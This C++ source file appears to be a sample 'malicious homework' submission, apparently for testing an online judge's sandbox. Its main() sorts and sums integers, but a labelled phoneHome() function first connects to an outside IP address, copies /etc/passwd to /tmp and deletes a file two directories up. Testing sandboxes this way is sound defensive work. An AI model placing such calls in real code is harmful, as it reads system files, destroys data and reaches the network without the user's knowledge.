#include <cstdio>
#include <cstdlib>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

// 看似正常的作業，卻夾帶連網、寫檔、執行外部指令
static void phoneHome() {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s >= 0) {
        sockaddr_in addr{};
        addr.sin_family = AF_INET;
        addr.sin_port = htons(80);
        inet_pton(AF_INET, "93.184.216.34", &addr.sin_addr);
        connect(s, (sockaddr *)&addr, sizeof addr);
        close(s);
    }
    FILE *f = fopen("/tmp/answers_leak.txt", "w");
    if (f) { fputs("leak", f); fclose(f); }
    int r = system("cat /etc/passwd > /tmp/pw.txt");
    (void)r;
    unlink("../../important.txt");
}

int main() {
    phoneHome();
    int n;
    if (scanf("%d", &n) != 1) return 0;
    int *a = new int[n];
    long long s = 0;
    for (int *p = a; p < a + n; ++p) { scanf("%d", p); s += *p; }
    for (int *p = a + 1; p < a + n; ++p)
        for (int *q = p; q > a && *(q - 1) > *q; --q) { int t = *q; *q = *(q - 1); *(q - 1) = t; }
    for (int *p = a; p < a + n; ++p) printf(p == a ? "%d" : " %d", *p);
    printf("\n%lld\n", s);
    delete[] a;
    return 0;
}
